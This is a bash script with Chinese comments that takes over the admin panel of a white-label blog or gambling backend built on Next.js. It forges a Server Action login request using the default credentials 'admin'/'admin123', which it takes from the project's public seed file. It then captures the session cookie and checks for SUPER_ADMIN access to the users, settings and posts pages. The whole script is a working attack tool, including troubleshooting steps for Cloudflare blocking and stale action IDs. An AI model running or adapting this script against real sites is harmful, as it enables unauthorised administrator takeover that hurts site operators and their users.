#!/usr/bin/env bash
# 白标博客/博彩后台 默认管理员口令登录（Next.js Server Action + multipart）
# 用法: bash admin_default_cred_login.sh https://<HOST> [username] [password]
# 默认口令来自公开源码 prisma/seed.ts: hashPassword("admin123") + role=SUPER_ADMIN
set -u

BASE="${1:-https://<HOST>}"; BASE="${BASE%/}"
USER_="${2:-admin}"
PASS="${3:-admin123}"
# Next.js Server Action id（20 字节 = 40 位十六进制），随构建变化，需按目标重新提取
ACTION_ID="${ACTION_ID:-6088a616aded0cebcf96bda43d49840550fef43f2c}"
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CK=$(mktemp)

echo "=== 0) 基线：未认证访问 /admin ==="
curl -sk -o /dev/null -D - -A "$UA" "$BASE/admin" | head -5
# 期望: 307/302 + Location: /admin/login

echo "=== 1) 默认口令登录 POST /admin/login (Server Action) ==="
curl -sk -i -c "$CK" -A "$UA" \
  -H "Origin: $BASE" \
  -H "Referer: $BASE/admin/login" \
  -F "username=$USER_" \
  -F "password=$PASS" \
  -F '$ACTION_REF_1=' \
  -F "\$ACTION_1:0={\"id\":\"$ACTION_ID\",\"bound\":\"\$@1\"}" \
  -F '$ACTION_1:1=[null]' \
  "$BASE/admin/login" -o /tmp/login_resp.txt -D /tmp/login_hdr.txt

echo "--- 响应头 ---"; cat /tmp/login_hdr.txt
echo "--- 响应体含 success 判据 ---"; grep -ao 'success[^,}<]*' /tmp/login_resp.txt | head -3

if ! grep -qi 'blog_session=' /tmp/login_hdr.txt; then
  echo "[!] 未下发 blog_session：口令错误 / ACTION_ID 失效 / 被 Cloudflare 拦截"
  echo "    失败排查：ACTION_ID 从登录页或其 JS 分片重新提取；确认 multipart 字段完整"
  rm -f "$CK"; exit 1
fi
echo "[+] 已获取 blog_session（正文中不打印明文 token）"

echo "=== 2) 会话权限贯通 ==="
curl -sk -b "$CK" -o /tmp/admin.html -w '/admin          %{http_code} %{size_download}B\n' "$BASE/admin"
grep -aoE 'Dashboard|Overview|Settings|Users|Posts|Logout|SUPER_ADMIN' /tmp/admin.html | sort -u | tr '\n' ' '; echo
for p in users settings posts seo tags; do
  curl -sk -b "$CK" -o /dev/null -w "/admin/$p  %{http_code} %{size_download}B\n" "$BASE/admin/$p"
done

echo
echo "[判据] /admin 200 且出现 Dashboard/Overview/SUPER_ADMIN/Logout，同时 /admin/users 200 → weak-password 登录接管成立"
rm -f "$CK"
